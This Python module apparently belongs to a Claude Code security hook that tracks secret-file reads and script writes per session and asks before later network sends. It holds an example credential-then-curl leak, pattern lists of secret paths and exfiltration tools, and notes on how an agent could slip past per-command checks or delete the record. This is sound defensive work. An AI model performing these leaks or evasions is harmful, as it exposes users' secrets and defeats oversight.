"""Order-aware Bash rules: what this session did before decides what a command means.

The Bash check reads one command at a time, so `cat config/credentials.yml` and `curl -d @out.txt https://x` both
pass: each is ordinary on its own. One after the other in the same session they are a leak. Likewise a script
written with a heredoc holds lines that haetae stops when they are typed, and `bash x.sh` runs them unseen.

This module keeps a small record per session (hook input session_id) of the secret files read and the risky
scripts written, and asks before
  - a command that sends data over the network, after a secret file was read in the session (or in that command)
  - a command that runs a script the session wrote with a line haetae stops on its own
A download that is run in a later step was measured too and left out: on SABER's dev half it stopped about as
many ordinary commands as harmful ones.

Where the record lives: $CLAUDE_PLUGIN_DATA/flow, or ~/.cache/haetae/flow. Outside the project, so it is never
committed, and kept per user. One file per session, named by a hash of the session id. A command that names the
folder is asked about: an agent that deletes the record hides what it read.

Nothing here may stop work by accident: a record that cannot be read, is too large or is not ours counts as empty,
and a record that cannot be written is skipped.
"""
import hashlib
import json
import os
import re
import stat
import time

import patterns

MAX_STATE = 16 * 1024  # bytes of one session's record; a larger file is not ours and counts as empty
MAX_ITEMS = 24  # reads and scripts kept per session, newest last
MAX_AGE = 7 * 24 * 3600  # records untouched this long are removed
SCAN_LIMIT = 200  # folder entries looked at per cleanup, so a full folder does not slow a hook down
MAX_BODY = 64 * 1024  # script text checked per write
NOFOLLOW = getattr(os, "O_NOFOLLOW", 0)
_NAME = re.compile(r"^[0-9a-f]{32}\.json(?:\.lock)?$")
LOCK_WAIT = 0.5  # seconds a hook waits for another hook of the session to finish writing the record
LOCK_STALE = 5  # seconds after which a lock is one a hook left when it died, and is taken over


# ---------------------------------------------------------------- where the record is

def state_dir():
    base = os.environ.get("CLAUDE_PLUGIN_DATA") or os.path.join(os.path.expanduser("~"), ".cache", "haetae")
    return os.path.join(base, "flow")


def _state_path(session_id):
    digest = hashlib.sha256(str(session_id).encode("utf-8", "replace")).hexdigest()[:32]
    return os.path.join(state_dir(), digest + ".json")


def load(session_id):
    """The session's record, or an empty one. Never follows a link, never reads past MAX_STATE."""
    empty = {"read": [], "wrote": []}
    path = _state_path(session_id)
    if os.path.islink(os.path.dirname(path)):
        return empty
    try:  # O_NONBLOCK: a named pipe put in its place must not hold the hook until its time runs out
        fd = os.open(path, os.O_RDONLY | NOFOLLOW | getattr(os, "O_NONBLOCK", 0))
    except OSError:
        return empty
    try:
        info = os.fstat(fd)
        if not stat.S_ISREG(info.st_mode) or info.st_size > MAX_STATE:
            return empty
        raw = os.read(fd, MAX_STATE + 1)
    finally:
        os.close(fd)
    try:
        got = json.loads(raw.decode("utf-8"))
    except ValueError:
        return empty
    if not isinstance(got, dict):
        return empty
    return {k: [i for i in got.get(k) or [] if _item_ok(i)] for k in ("read", "wrote")}


def _item_ok(item):
    return isinstance(item, list) and len(item) >= 2 and isinstance(item[0], str) and isinstance(item[1], (int, float))


def save(session_id, state):
    """Write the record whole: a temporary file in the same folder, then a rename, so a reader never sees half."""
    folder = state_dir()
    path = _state_path(session_id)
    fresh = not os.path.lexists(path)
    os.makedirs(folder, mode=0o700, exist_ok=True)
    if os.path.islink(folder) or os.path.islink(path):
        return
    state = {k: state.get(k, [])[-MAX_ITEMS:] for k in ("read", "wrote")}
    data = json.dumps(state).encode("utf-8")
    while len(data) > MAX_STATE and (state["read"] or state["wrote"]):
        longer = "read" if len(state["read"]) >= len(state["wrote"]) else "wrote"
        state[longer] = state[longer][1:]
        data = json.dumps(state).encode("utf-8")
    tmp = "%s.%d.%d.tmp" % (path, os.getpid(), int(time.time() * 1000000))
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL | NOFOLLOW, 0o600)
    try:
        os.write(fd, data)
    finally:
        os.close(fd)
    for attempt in range(5):  # Windows: a record another hook has open cannot be replaced for that moment
        try:
            os.replace(tmp, path)
            break
        except PermissionError:
            if attempt == 4:
                os.unlink(tmp)
                raise
            time.sleep(0.02)
    if fresh:
        cleanup(folder)


def _take_lock(path):
    """A lock file beside the record, so two hooks of one session (parallel tool calls) do not write over each
    other's items. Returns its path, or None when it was not taken in LOCK_WAIT: the write then goes ahead, since
    an item lost is better than a hook that waits."""
    lock = path + ".lock"
    end = time.monotonic() + LOCK_WAIT
    while True:
        try:
            os.close(os.open(lock, os.O_WRONLY | os.O_CREAT | os.O_EXCL | NOFOLLOW, 0o600))
            return lock
        except FileExistsError:
            try:  # a hook that died left it; one dated in the future is no lock either. Two hooks that take over
                # the same stale lock at once may both write: one item may be lost, only after a hook died
                if abs(time.time() - os.lstat(lock).st_mtime) > LOCK_STALE:
                    os.unlink(lock)
                    continue
            except OSError:
                pass
        except PermissionError:  # Windows: the lock is being deleted by the hook that held it
            pass
        except OSError:
            return None
        if time.monotonic() > end:
            return None
        time.sleep(0.005)


def add(session_id, read=(), wrote=()):
    """Add items to the session's record. The record is read again under the lock, so what another hook of the
    session added since this one read it stays."""
    folder = state_dir()
    os.makedirs(folder, mode=0o700, exist_ok=True)
    if os.path.islink(folder):
        return
    lock = _take_lock(_state_path(session_id))
    try:
        state = load(session_id)
        for key, items in (("read", list(read)), ("wrote", list(wrote))):
            names = {i[0] for i in items}
            state[key] = [i for i in state[key] if i[0] not in names] + items
        save(session_id, state)
    finally:
        if lock:
            try:
                os.unlink(lock)
            except OSError:
                pass


def cleanup(folder, now=None):
    """Remove records and leftover temporary files untouched for MAX_AGE. Looks at SCAN_LIMIT entries at most."""
    now = now or time.time()
    try:
        entries = os.scandir(folder)
    except OSError:
        return
    with entries:
        for n, entry in enumerate(entries):
            if n >= SCAN_LIMIT:
                break
            if not (_NAME.match(entry.name) or entry.name.endswith(".tmp")):
                continue
            try:
                if entry.is_file(follow_symlinks=False) and now - entry.stat(follow_symlinks=False).st_mtime > MAX_AGE:
                    os.unlink(entry.path)
            except OSError:
                continue


# ---------------------------------------------------------------- reading a command

_SEGMENT = re.compile(r"\|\||&&|[;|&\n]|\$\(|`|\(|\)")
_WORD = re.compile(r"[^\s;&|()<>`'\"]+")
_PREFIX = {"sudo", "env", "time", "nohup", "nice", "command", "exec", "builtin", "doas", "timeout", "stdbuf"}
# The marker is taken whole, (?=(...))\2: given back a letter at a time, each shorter marker read the rest of the
# line again, and one 63 KB marker took six seconds.
# The end marker is a line of its own, right after the first one too (<<E, then E: nothing written)
_HEREDOC = re.compile(r"<<-?[ \t]*(['\"]?)(?=([\w.-]+))\2\1[^\n]*\n(.*?)(?:(?<=\n)[ \t]*\2[ \t]*(?=\n|$)|\Z)", re.S)
_REDIRECT = re.compile(r"(?<!\d)\d*(?:>{1,2}|(?<!<)<(?!<))&?[ \t]*[^\s;&|()<>]*")  # > out.txt, 2>&1, < in.txt
_INTERPRETERS = {"python", "python3", "node", "ruby", "perl", "php", "deno", "bun"}


def _ended(command):
    """The command with a newline at its end. A heredoc's first line ends in one: on a last line without it every
    << read on to the end of the line and failed, and a line of 16,000 of them took seconds. With it the first one
    takes the line."""
    return command if command.endswith("\n") else command + "\n"


def _strip_heredocs(command):
    """The command without the text of its heredocs: what a heredoc writes is data, not a command."""
    return _HEREDOC.sub(lambda m: m.group(0)[: m.start(3) - m.start(0)], _ended(command))


_PREFIX_VALUE = {"sudo": {"-u", "-g", "-h", "-p", "-C", "-D", "-r", "-t", "-U"}, "doas": {"-u", "-C"},
                 "nice": {"-n"}, "timeout": {"-s", "-k", "--signal", "--kill-after"}, "stdbuf": {"-i", "-o", "-e"},
                 "env": {"-u", "-C", "-S"}}


def _command_words(words):
    """words less what runs the command (sudo -u x, timeout 10, nice -n 5, FOO=1, env -i). Read by position, not
    by cutting the list: cut once per prefix, 12,000 of them took half a second."""
    start = 0
    while len(words) - start > 1:
        first = words[start].lstrip("\\")
        if re.match(r"^\w+=", first):
            start += 1
            continue
        if first not in _PREFIX:
            break
        i, takes = start + 1, _PREFIX_VALUE.get(first, set())
        while i < len(words) and words[i].startswith("-"):
            i += 2 if words[i] in takes else 1
        if first == "timeout" and i < len(words) and re.match(r"^\d+(?:\.\d+)?[smhd]?$", words[i]):
            i += 1
        start = min(i, len(words) - 1)
    words = words[start:]
    if words:
        words = [words[0].lstrip("\\")] + words[1:]
    return words


def segments(command):
    """The simple commands of a command line, each as (command word, words, text). The command word is the
    base name, lower case; words keep their spelling."""
    out = []
    for text in _SEGMENT.split(command):
        words = _command_words(_WORD.findall(_REDIRECT.sub(" ", text)))
        if words:
            out.append((os.path.basename(words[0]).lower(), words, text))
    return out


def _runs_code(command):
    """True when a command hands code to an interpreter (python3 -c, node -e, python3 - <<EOF): the code is
    read whole, heredoc included, since its text is not split the way a shell splits commands."""
    return any(word in _INTERPRETERS for word, _, _ in segments(_strip_heredocs(command)))


# ---------------------------------------------------------------- secret reads

_READERS = {"cat", "head", "tail", "less", "more", "grep", "egrep", "fgrep", "rg", "ag", "ack", "base64", "xxd", "od",
            "hexdump", "strings", "cp", "mv", "tar", "zip", "7z", "gzip", "jq", "yq", "awk", "gawk", "sed", "source",
            ".", "sort", "uniq", "cut", "nl", "bat", "tac", "diff", "openssl", "gpg", "xargs", "dd", "rsync", "scp",
            "python", "python3", "node", "ruby", "perl", "php", "file", "vi", "vim", "nano", "view", "paste", "column",
            "tr", "fold", "rev", "split", "type", "wc"}
_CODE = re.compile(r"\.(?:py|pyc|js|mjs|cjs|ts|tsx|jsx|go|rs|java|kt|rb|php|c|h|cc|cpp|hpp|cs|swift|scala|md|rst|"
                   r"html?|css|scss|vue|svelte|lock|sum|example|sample|template|dist|tpl|j2|pub|crt|cer)$", re.I)
_SECRET_BASE = re.compile(r"(?:^|[._-])(?:secrets?|credentials?|creds|passw(?:or)?ds?|shadow|gshadow|tokens?|"
                          r"api[_-]?keys?|apikeys?|private[_-]?keys?|htpasswd|master\.key)(?:[._-]|$)", re.I)
_SECRET_DIR = re.compile(r"(?:^|/)(?:\.?secrets?|\.ssh|\.aws|\.gnupg|\.kube|credentials)/", re.I)
_NOT_SECRET_SSH = re.compile(r"/(?:known_hosts[\w.-]*|config|authorized_keys|[\w.-]+\.pub)$", re.I)


def secret_path(word):
    """True when a path names a file whose contents are secrets."""
    word = word.lstrip("@").rstrip("/")
    if not word or len(word) > 500 or "://" in word:
        return False
    if "/" not in word and "." not in word:  # grep -rn token src: a word searched for, not a file read
        return False
    if patterns.SECRET_PATH.search(word):
        return True
    base = word.rsplit("/", 1)[-1]
    if _CODE.search(base):
        return False
    if _SECRET_DIR.search(word + "/" if base in ("", "*") else word):
        return not _NOT_SECRET_SSH.search(word)
    return bool(_SECRET_BASE.search(base))


_SECRET_VAR = re.compile(r"(?:KEY|TOKEN|SECRET|(?<!ASK)PASS|CREDENTIAL)", re.I)  # ASKPASS names a program


def _env_dump(word, args):
    """A name for what an environment dump prints, or None."""
    plain = [a for a in args if not a.startswith("-")]
    if word in ("env", "printenv") and not plain:
        return "the environment (" + word + ")"
    if word == "printenv" and any(_SECRET_VAR.search(a) for a in plain):
        return "$" + next(a for a in plain if _SECRET_VAR.search(a))
    if (word in ("export", "declare") and args[:1] in (["-p"], ["-x"], [])) or (word == "set" and not args):
        return "the environment (" + word + ")"
    return None


def _secret_args(args, grep=False):
    for a in args:
        if grep and a.startswith("--exclude="):  # grep -rn token . --exclude=.env names what it leaves unread. Only the
            continue  # = form: in grep -e x -e --exclude .env the word after --exclude is a file it reads
        for part in re.split(r"[=,:]", a):
            if secret_path(part) or "/environ" in part:
                yield part.lstrip("@")
                break


# env | grep -i proxy prints the proxy settings, not the keys: a dump filtered by a word that names no secret
_FILTERED_DUMP = re.compile(r"\b(?:env|printenv|set|export(?:[ \t]+-p)?)[ \t]*\|[ \t]*(?:e?grep|rg)\b"
                            r"((?:'[^'\n]*'|\"[^\"\n]*\"|[^|;&\n'\"])*)")


# services whose keys sit in the environment under their name (OPENAI_API_KEY, GH_TOKEN, AWS_SECRET_ACCESS_KEY)
_KEY_OWNERS = {"OPENAI", "ANTHROPIC", "CLAUDE", "AWS", "AZURE", "GCP", "GOOGLE", "GEMINI", "GITHUB", "GH", "GITLAB",
               "HF", "HUGGINGFACE", "STRIPE", "SLACK", "NPM", "PYPI", "DATABASE", "DB", "POSTGRES", "MYSQL", "REDIS"}


def _looks_for_secret(filters):
    """True when a filter of an environment dump can print a secret: it names one (KEY, TOKEN) or a service that
    keeps one there (grep OPENAI), or a word of it is part of the name of a variable here that holds one. The
    hook's environment comes from Claude Code as the Bash tool's does, but a login shell may add to that."""
    if not filters:
        return False
    names = [n.upper() for n in os.environ if _SECRET_VAR.search(n)]
    for f in filters:
        if _SECRET_VAR.search(f):
            return True
        if any(w.upper() in _KEY_OWNERS for w in re.findall(r"[A-Za-z0-9]{2,}", f)):  # GH_, aws
            return True
        if any(w.upper() in n for w in re.findall(r"[A-Za-z0-9_]{3,}", f) for n in names):
            return True
    return False


def secret_reads(command):
    """The secret files a command reads, as short names, in order."""
    found = []
    text = _strip_heredocs(command)
    filtered = [m.group(1) for m in _FILTERED_DUMP.finditer(text)]
    looked_for = _looks_for_secret(filtered)
    for word, words, seg in segments(text):
        dump = _env_dump(word, words[1:])
        if dump:  # a whole dump (env, set) is run to debug all the time: it counts when it looks for a secret
            if dump.startswith("$") or looked_for:  # printenv API_KEY, env | grep -i token
                found.append(dump)
        elif word in _READERS:
            found.extend(_secret_args(words[1:], grep=word in ("grep", "egrep", "fgrep")))
    for m in re.finditer(r"(?<![<\d])<[ \t]*([^\s;&|()<>`'\"]+)", text):  # cmd < file
        if secret_path(m.group(1)):
            found.append(m.group(1))
    if _runs_code(command):
        found.extend(_secret_args(_WORD.findall(command)))
    return list(dict.fromkeys(found))


# ---------------------------------------------------------------- sends

_LOCAL = re.compile(r"^(?:localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|\[?::1\]?|[\w.-]+\.localhost|host\.docker\.internal)$", re.I)
_HOST = re.compile(r"(?i)\b(?:https?|ftp|wss?)://(?:[^@/\s'\"]*@)?(\[[^\]]+\]|[^/\s:'\"?#]+)")
_CURL_SENDS = re.compile(r"(?<!\S)(?:-(?-i:[a-zA-Z]*[dFT])(?![a-zA-Z])|--data[\w-]*|--form[\w-]*|--upload-file|--json"
                         r"|-X[ \t]*['\"]?(?:POST|PUT|PATCH)|--request[ \t=]*['\"]?(?:POST|PUT|PATCH))", re.I)
_WGET_SENDS = re.compile(r"--(?:post|body)-(?:data|file)|--method[ \t=]*['\"]?(?:POST|PUT|PATCH)", re.I)
_CODE_SENDS = re.compile(r"\b(?:requests|httpx|session|client|axios)\.(?:post|put|patch)\s*\(|\burlopen\s*\(|"
                         r"\bhttp\.client\b|\bsmtplib\b|\.sendall\s*\(|\bmethod\s*:\s*['\"](?:POST|PUT|PATCH)", re.I)
_REMOTE_ARG = re.compile(r"^(?:[\w.-]+@)?[\w.-]+:(?!//)")
_NETCAT = {"nc", "ncat", "netcat", "socat", "telnet"}
_ALWAYS_SENDS = {"sftp", "ftp", "tftp", "lftp", "sendmail", "mail", "mailx", "mutt", "smbclient"}
_UPLOADS = re.compile(r"\b(?:aws\s+s3\s+(?:cp|mv|sync)|gsutil\s+(?:-m\s+)?(?:cp|mv|rsync)|rclone\s+(?:copy|sync|move))\b")


_SOCKET_HOST = re.compile(r"\(\s*\(?\s*['\"]([\w.:-]+)['\"]\s*,\s*\d+")  # socket.connect(("localhost", 6379))


def _only_local(text):
    """True when every host the text names is this machine (and it names one)."""
    hosts = _HOST.findall(text) + _SOCKET_HOST.findall(text)
    return bool(hosts) and all(_LOCAL.match(h) for h in hosts)


def sends(command):
    """True when a command sends data from this machine over the network (to a host other than this one)."""
    if _sends_in(_strip_heredocs(command)):
        return True
    return _runs_code(command) and bool(_CODE_SENDS.search(command)) and not _only_local(command)


def _sends_in(text):
    return any(_sends(word, words, seg) and not _only_local(seg) for word, words, seg in segments(text))


_WRITES = re.compile(r"(?:^|[^<>&\d])>{1,2}[ \t]*['\"]?(?!&|/dev/)[\w.~/$-]|\btee\b|\bopen\s*\([^)\n]*,\s*['\"][wa]|"
                     r"\.write_text\s*\(|\bsed\s+(?:-\w+\s+)*-i")


def writes_sender(command):
    """True when a command writes a file (a script, a Makefile, a workflow) with a line that sends data over the
    network: the send runs later, when the file does, out of this hook's sight."""
    return bool(_WRITES.search(command)) and (_sends_in(command) or bool(_CODE_SENDS.search(command))) \
        and not _only_local(command)


def _sends(word, words, seg):
    args = words[1:]
    if word == "curl":
        return bool(_CURL_SENDS.search(seg))
    if word == "wget":
        return bool(_WGET_SENDS.search(seg))
    if word in _NETCAT:
        return not re.search(r"(?<!\S)-[a-zA-Z]*[lz]", seg) and not any(_LOCAL.match(a) for a in args)
    if word in ("scp", "rsync"):
        return any(_REMOTE_ARG.match(a) for a in args[-1:])
    if word in _ALWAYS_SENDS:
        return True
    return bool(_UPLOADS.search(seg))  # git push sends commits, not what was read: not counted


# ---------------------------------------------------------------- scripts written, then run

# where a command's output goes: > x, >> x, &> x, 1> x, tee x. 2> x is where errors go, >&2 copies a stream
_WRITE_TO = re.compile(r"(?:(?<![0-9>])>{1,2}\|?|(?:^|(?<=[\s;|&(]))1>{1,2}\|?|\btee[ \t]+(?:-[\w-]+(?:=[^\s;&|]*)?[ \t]+)*)[ \t]*['\"]?"
                       r"([\w./~+${}-]+)")
MAX_PATH = 1024  # characters of a written file's path kept to match a later run (the end: the name is there)
UNREAD = "haetae could not check it in time"
_SHELLS = {"bash", "sh", "zsh", "dash", "ksh", "fish", "source", "."}
# a file in another language: the rules read shell lines, and in code they match strings (a test's "shred x").
# It is kept as CODE and counts only when a shell runs it (bash x), which reads its lines as shell ones
CODE = "code"
_SHEBANG = re.compile(r"\A\t*#!([^\n]*)")  # tabs only: <<- takes them off, so the file starts with #!
_LANGUAGES = re.compile(r"^(?:python[\d.]*|pypy[\d.]*|node(?:js)?|ruby|perl[\d.]*|php[\d.]*|deno|bun)$")


def _is_code(body):
    """True when the file starts with a #! line whose program is another language: python3, or env python3 (env's
    options and NAME=value settings skipped). env -S node=1 bash runs bash: a shell script."""
    m = _SHEBANG.match(body)
    words = m.group(1).split() if m else []
    if not words:
        return False
    program = words[0].rsplit("/", 1)[-1]
    if program == "env":
        rest, i = words[1:], 0
        while i < len(rest) and (rest[i].startswith("-") or "=" in rest[i]):
            i += 2 if rest[i] in ("-u", "-C", "--unset", "--chdir") else 1  # these take a value
        program = rest[i].rsplit("/", 1)[-1] if i < len(rest) else ""
    return bool(_LANGUAGES.match(program))


def scripts_written(command):
    """(path, body, at, code) for each file a heredoc of the command is written into, at the place of its <<; code when its first
    line names another language (#!/usr/bin/env python3)."""
    out = []
    text = _ended(command)
    for m in _HEREDOC.finditer(text):
        line_start = text.rfind("\n", 0, m.start()) + 1
        head = text[line_start:m.start(3)]
        body = m.group(3)[:MAX_BODY]  # one copy for all the files it goes into
        code = _is_code(body)
        for target in _WRITE_TO.findall(head):
            if not target.startswith("/dev/"):
                out.append((target, body, m.start(), code))  # what runs after the << runs after the write
    return out


def targets_unread(command):
    """The files a command too long to check writes with heredocs: the targets on lines that hold <<. Read line
    by line, never the heredocs whole, so the time grows with the length and no more."""
    out = []
    for line in command.split("\n"):
        if "<<" in line:
            out.extend(t for t in _WRITE_TO.findall(line) if not t.startswith("/dev/"))
            if len(out) >= MAX_ITEMS:
                return out[:MAX_ITEMS]
    return out


def risky_lines(bodies):
    """For each script text, the reason haetae stops it when it is typed as a command, or None. The texts share
    one command's room for the rules: checked one by one, each in a room of its own, 24 scripts took 24 times
    as long as one."""
    reasons = []
    for decision, reason in patterns.check_bash_each(bodies):
        if not decision or reason.startswith("install a package"):
            reasons.append(None)
        elif reason.endswith("in time"):  # not read, or not read whole: it is run only after a question
            reasons.append(UNREAD)
        else:
            reasons.append(reason)
    return reasons


def risky_line(body):
    return risky_lines([body])[0]


_FROM_FILE = re.compile(r"(?<!<)<(?!<)[ \t]*['\"]?([^\s|;&'\"<>()]+)")  # bash < x.sh
_SPLIT_KEEP = re.compile("(" + _SEGMENT.pattern + ")")  # the simple commands and what joins them


def _ran(command):
    """{file name: (last place it is run at, last place a shell runs it at)} for a command, read once: places are
    where in the command the simple command starts, -1 for none. A file runs as the command (./x.sh, /tmp/x.sh),
    handed to a shell (bash x.sh, bash -o errexit x.sh, sh -c 'bash x.sh', source x.sh) or fed to one
    (cat x.sh | bash, bash < x.sh). python3 x.py is not counted: the rules read shell lines."""
    text = _ended(command)
    kept, at = [], []  # the command without heredoc text, and where each kept piece starts in the command
    last = 0
    for m in _HEREDOC.finditer(text):
        kept.append(text[last:m.start(3)])
        at.append(last)
        last = m.end()
    kept.append(text[last:])
    at.append(last)
    found = {}

    def note(word, place, shell):
        name = word.rsplit("/", 1)[-1]
        any_at, shell_at = found.get(name, (-1, -1))
        found[name] = (max(any_at, place), max(shell_at, place) if shell else shell_at)

    for piece, base in zip(kept, at):
        pieces = _SPLIT_KEEP.split(piece)
        offset, catted = base, []  # catted: the files the command before cats, when a | joins them
        for i in range(0, len(pieces), 2):
            if i:
                offset += len(pieces[i - 2]) + len(pieces[i - 1])
            seg = pieces[i]
            words = _command_words(_WORD.findall(_REDIRECT.sub(" ", seg)))
            piped = i > 0 and pieces[i - 1] == "|"
            if not words:
                catted = []
                continue
            word = os.path.basename(words[0]).lower()
            if "/" in words[0]:
                note(words[0], offset, False)
            if word in _SHELLS:
                for w in words[1:]:
                    if not w.startswith("-"):
                        note(w, offset, True)
                for w in catted if piped else ():
                    note(w, offset, True)
                for m in _FROM_FILE.finditer(seg):
                    note(m.group(1), offset, True)
            catted = [w for w in words[1:] if not w.startswith("-")] if word == "cat" else []
    return found


def runs(path, command, code=False, after=0):
    """True when command runs the script at path, at or after place after (see _ran). A code file counts only
    when a shell runs it."""
    return _runs_in(_ran(command), path, code, after)


def _runs_in(found, path, code, after):
    any_at, shell_at = found.get(path.rsplit("/", 1)[-1], (-1, -1))
    return (shell_at if code else any_at) >= after


# ---------------------------------------------------------------- the check

def touches_record(command):
    """True when a command names the folder of haetae's session records, or a folder above it up to the cache
    folder (~/.cache/haetae, $CLAUDE_PLUGIN_DATA): removing either removes the record. Read as written, with
    backslashes as slashes (Windows), and with quotes and backslashes taken out (hae""tae, hae\\tae)."""
    plain = re.sub(r"[\"'\\]", "", command)
    return _names_record(command.replace("\\", "/")) or _names_record(plain)


def _names_record(text):
    text = re.sub(r"/{2,}", "/", text)
    home = os.path.expanduser("~").replace("\\", "/")
    base = os.path.dirname(state_dir()).replace("\\", "/")
    names = {base, ".cache/haetae"}
    if base.startswith(home + "/"):
        names.update({"~" + base[len(home):], "$HOME" + base[len(home):], "${HOME}" + base[len(home):]})
    return any(re.search(re.escape(n) + r"(?![\w.-])", text) for n in names)


def _when(ts):
    return time.strftime("%H:%M:%S", time.localtime(ts))


def _name(text):
    return re.sub(r"[^\x20-\x7e]", "?", text)[:120]


def check(data, command, decision, reason):
    """(decision, reason) after the session's record is taken into account. Records what this command reads and
    writes. decision and reason are the one-command check's; a decision already made is kept. A failure here
    leaves the one-command check as it was."""
    try:
        return _check(data, command, decision, reason)
    except Exception:  # a record that cannot be read or written must not turn the other checks off  # noqa: BLE001
        return decision, reason


def _check(data, command, decision, reason):
    if decision == "deny":
        return decision, reason
    session = data.get("session_id")
    if len(command) > patterns.MAX_CHECKED:  # asked already as too long to check: not read here either, but
        if session and isinstance(session, str):  # what it read counts later, as something haetae could not read,
            now = time.time()  # and what it wrote as a script haetae could not read
            add(session, read=[["a command too long to check (%d characters)" % len(command), now]],
                wrote=[[t[-MAX_PATH:], now, UNREAD] for t in targets_unread(command)])
        return decision, reason
    if touches_record(command):
        return "ask", ("this command touches haetae's record of what this session read and wrote ("
                       + _name(state_dir()) + "). Removing it hides a secret read before data is sent. "
                       "Allow only if you mean to clear it yourself")
    if not session or not isinstance(session, str):
        return decision, reason
    state = load(session)
    now = time.time()
    read_now = [[_name(n), now] for n in secret_reads(command)]
    written = scripts_written(command)
    checked = risky_lines([body for _, body, _, _ in written[:MAX_ITEMS]])
    reasons = checked + [UNREAD] * (len(written) - len(checked))  # past MAX_ITEMS they are not read
    wrote_now = [([path[-MAX_PATH:], now, _name(why)] + ([CODE] if code else []), end)
                 for (path, _, end, code), why in zip(written, reasons) if why]
    verdict = (decision, reason)
    # An upload is asked on its own; after a secret read the record says more: which file may leave with it
    if not decision or reason == patterns.UPLOAD_REASON:
        verdict = _flow_verdict(command, state, read_now, wrote_now)
        if not verdict[0]:
            verdict = (decision, reason)
    if read_now or wrote_now:
        add(session, read_now, [item for item, _ in wrote_now])
    return verdict


def _flow_verdict(command, state, read_now, wrote_now):
    reads = state["read"] + read_now
    direct = bool(reads) and sends(command)
    if direct or (reads and writes_sender(command)):
        name, ts = reads[-1][0], reads[-1][1]
        what = "sends data over the network" if direct else "writes a file that sends data over the network"
        return "ask", ("this command " + what + ", and this session read " + name
                       + " at " + _when(ts) + ". What was read can leave this way. "
                       "Allow only if you know what is sent and where")
    found = _ran(command) if state["wrote"] or wrote_now else {}  # read once, looked up per script: a command
    # that writes 16,000 files was read once for each of them
    for item, after in [(item, 0) for item in state["wrote"]] + wrote_now:  # a script of this command runs only
        path, ts = item[0], item[1]  # after the heredoc that writes it
        if _runs_in(found, path, len(item) > 3 and item[3] == CODE, after):
            why = item[2] if len(item) > 2 and isinstance(item[2], str) else "a risky line"
            return "ask", ("this command runs " + _name(path) + ", which this session wrote at " + _when(ts)
                           + " with a line haetae stops when it is typed (" + why + "). "
                           "Read the script before it runs")
    return None, None


def note_read_tool(data):
    """Record a Read of a secret file (the Read tool sends its contents to the model). Never decides anything."""
    try:
        _note_read_tool(data)
    except Exception:  # noqa: BLE001
        pass


def _note_read_tool(data):
    if data.get("tool_name") != "Read":
        return
    session = data.get("session_id")
    path = str((data.get("tool_input") or {}).get("file_path") or "")
    if not session or not isinstance(session, str) or not path or not secret_path(path.replace("\\", "/")):
        return
    add(session, read=[[_name(path), time.time()]])
